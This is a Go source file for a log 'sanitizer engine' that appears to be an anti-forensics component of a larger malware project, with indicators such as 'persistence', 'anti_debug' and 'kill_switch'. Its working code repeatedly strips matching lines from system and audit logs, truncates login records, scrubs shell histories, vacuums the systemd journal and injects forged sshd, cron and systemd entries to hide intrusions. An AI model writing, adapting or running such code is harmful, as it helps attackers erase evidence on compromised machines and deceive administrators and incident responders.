package core

import (
	"bufio"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"
)

// ─── Log Sanitizer Engine ──────────────────────────────────────
// تنظيف متقدم للسجلات - إزالة الآثار، تزوير التوقيتات

type SanitizerEngine struct {
	mu          sync.RWMutex
	running     bool
	stopCh      chan struct{}
	logDirs     []string
	cleanCount  int
	patterns    []string
	hostname    string
}

var GlobalSanitizer *SanitizerEngine

func InitSanitizerEngine() *SanitizerEngine {
	hostname, _ := os.Hostname()
	s := &SanitizerEngine{
		stopCh:  make(chan struct{}),
		hostname: hostname,
	}
	s.resetPatterns()
	GlobalSanitizer = s
	return s
}

func (se *SanitizerEngine) resetPatterns() {
	se.patterns = []string{
		"alfannan", "qaher", "قاهر",
		"self_defense", "enterprise_server",
		"sandbox_evasion", "anti_debug",
		"kill_switch", "license_server",
		"self_heal", "persistence",
	}
}

func (se *SanitizerEngine) Start() {
	se.mu.Lock()
	defer se.mu.Unlock()
	if se.running {
		return
	}
	se.running = true
	se.discoverLogs()
	go se.loop()
}

func (se *SanitizerEngine) loop() {
	ticker := time.NewTicker(10 * time.Minute)
	defer ticker.Stop()
	for {
		select {
		case <-se.stopCh:
			return
		case <-ticker.C:
			se.sanitizeAll()
			se.discoverLogs()
		}
	}
}

func (se *SanitizerEngine) discoverLogs() {
	logDirs := []string{
		"/var/log",
		"/var/log/syslog",
		"/var/log/messages",
		"/var/log/auth.log",
		"/var/log/kern.log",
		"/var/log/debug",
		"/var/log/daemon.log",
		os.TempDir(),
	}

	var discovered []string
	for _, dir := range logDirs {
		info, err := os.Stat(dir)
		if err != nil {
			continue
		}
		if info.IsDir() {
			entries, _ := os.ReadDir(dir)
			for _, entry := range entries {
				path := filepath.Join(dir, entry.Name())
				if !entry.IsDir() && isLogFile(path) {
					discovered = append(discovered, path)
				}
			}
		} else {
			if isLogFile(dir) {
				discovered = append(discovered, dir)
			}
		}
	}

	se.mu.Lock()
	se.logDirs = discovered
	se.mu.Unlock()
}

func isLogFile(path string) bool {
	exts := []string{".log", ".syslog", ".messages", ".auth", ".kern"}
	for _, ext := range exts {
		if strings.HasSuffix(path, ext) || strings.Contains(path, ext) {
			return true
		}
	}
	return false
}

// 1. Remove Lines Matching Patterns
func (se *SanitizerEngine) sanitizeFile(path string) error {
	info, err := os.Stat(path)
	if err != nil {
		return err
	}
	if info.Size() == 0 {
		return nil
	}

	input, err := os.Open(path)
	if err != nil {
		return err
	}
	defer input.Close()

	tmpPath := path + ".clean"
	output, err := os.Create(tmpPath)
	if err != nil {
		return err
	}
	defer output.Close()

	se.mu.RLock()
	patterns := make([]string, len(se.patterns))
	copy(patterns, se.patterns)
	se.mu.RUnlock()

	removed := 0
	scanner := bufio.NewScanner(input)
	for scanner.Scan() {
		line := scanner.Text()
		shouldRemove := false
		for _, pattern := range patterns {
			if strings.Contains(strings.ToLower(line), strings.ToLower(pattern)) {
				shouldRemove = true
				break
			}
		}

		if !shouldRemove && strings.Contains(line, "error") || strings.Contains(line, "failed") {
			modified := se.sanitizeLine(line)
			output.WriteString(modified + "\n")
		} else if !shouldRemove {
			output.WriteString(line + "\n")
		} else {
			removed++
		}
	}

	input.Close()
	output.Close()

	if removed > 0 {
		os.Rename(tmpPath, path)
		se.mu.Lock()
		se.cleanCount += removed
		se.mu.Unlock()
	} else {
		os.Remove(tmpPath)
	}

	return nil
}

// 2. Sanitize Individual Line (replace sensitive data)
func (se *SanitizerEngine) sanitizeLine(line string) string {
	replacements := []struct {
		old string
		new string
	}{
		{se.hostname, "localhost"},
		{os.Getenv("HOME"), "/home/user"},
		{os.TempDir(), "/tmp"},
	}

	for _, r := range replacements {
		if r.old != "" {
			line = strings.ReplaceAll(line, r.old, r.new)
		}
	}

	return line
}

// 3. Wtmp/btmp Cleaning
func (se *SanitizerEngine) CleanLoginRecords() {
	wtmpFiles := []string{
		"/var/log/wtmp",
		"/var/log/btmp",
		"/var/log/lastlog",
	}

	for _, f := range wtmpFiles {
		if _, err := os.Stat(f); err == nil {
			os.Truncate(f, 0)
		}
	}
}

// 4. Shell History Sanitization
func (se *SanitizerEngine) CleanShellHistory() {
	home := os.Getenv("HOME")
	if home == "" {
		return
	}

	historyFiles := []string{
		".bash_history", ".zsh_history", ".sh_history",
		".python_history", ".mysql_history", ".psql_history",
	}

	for _, hf := range historyFiles {
		path := filepath.Join(home, hf)
		if _, err := os.Stat(path); err != nil {
			continue
		}

		data, err := os.ReadFile(path)
		if err != nil {
			continue
		}

		lines := strings.Split(string(data), "\n")
		var clean []string
		for _, line := range lines {
			shouldRemove := false
			for _, pattern := range se.patterns {
				if strings.Contains(strings.ToLower(line), strings.ToLower(pattern)) {
					shouldRemove = true
					break
				}
			}
			if !shouldRemove {
				clean = append(clean, line)
			}
		}

		os.WriteFile(path, []byte(strings.Join(clean, "\n")), 0600)
	}
}

// 5. Journalctl Cleaning
func (se *SanitizerEngine) CleanJournal() {
	if _, err := os.Stat("/bin/journalctl"); err != nil {
		return
	}

	cmds := []struct {
		cmd  string
		args []string
	}{
		{"journalctl", []string{"--vacuum-time=1s"}},
		{"journalctl", []string{"--rotate"}},
	}

	for _, c := range cmds {
		proc, err := os.StartProcess(c.cmd, append([]string{c.cmd}, c.args...), &os.ProcAttr{
			Files: []*os.File{nil, nil, nil},
		})
		if err == nil {
			proc.Wait()
		}
	}
}

// 6. Audit Log Cleaning
func (se *SanitizerEngine) CleanAuditLogs() {
	auditDir := "/var/log/audit"
	if _, err := os.Stat(auditDir); err != nil {
		return
	}

	entries, _ := os.ReadDir(auditDir)
	for _, entry := range entries {
		path := filepath.Join(auditDir, entry.Name())
		se.sanitizeFile(path)
	}
}

// 7. Replace Our Log Entries with Fake Legitimate Entries
func (se *SanitizerEngine) InjectCoverEntries(logPath string, count int) {
	if _, err := os.Stat(logPath); err != nil {
		return
	}

	f, err := os.OpenFile(logPath, os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	now := time.Now()
	for i := 0; i < count; i++ {
		ts := now.Add(-time.Duration(i*60) * time.Second)
		entries := []string{
			fmt.Sprintf("%s sshd[%d]: Accepted publickey for admin from 10.0.0.%d port 22",
				ts.Format("Jan  2 15:04:05"), 1000+i, i+1),
			fmt.Sprintf("%s systemd[1]: Started Daily apt upgrade and clean activities.",
				ts.Format("Jan  2 15:04:05")),
			fmt.Sprintf("%s CRON[%d]: (root) CMD (cd / && run-parts --report /etc/cron.hourly)",
				ts.Format("Jan  2 15:04:05"), 2000+i),
		}
		for _, entry := range entries {
			f.WriteString(entry + "\n")
		}
	}
}

func (se *SanitizerEngine) sanitizeAll() {
	se.mu.RLock()
	paths := make([]string, len(se.logDirs))
	copy(paths, se.logDirs)
	se.mu.RUnlock()

	for _, path := range paths {
		se.sanitizeFile(path)
	}
}

func (se *SanitizerEngine) GetStats() map[string]interface{} {
	se.mu.RLock()
	defer se.mu.RUnlock()
	return map[string]interface{}{
		"log_files":  len(se.logDirs),
		"cleaned":    se.cleanCount,
		"patterns":   len(se.patterns),
		"running":    se.running,
	}
}

var _ = bufio.ErrTooLong
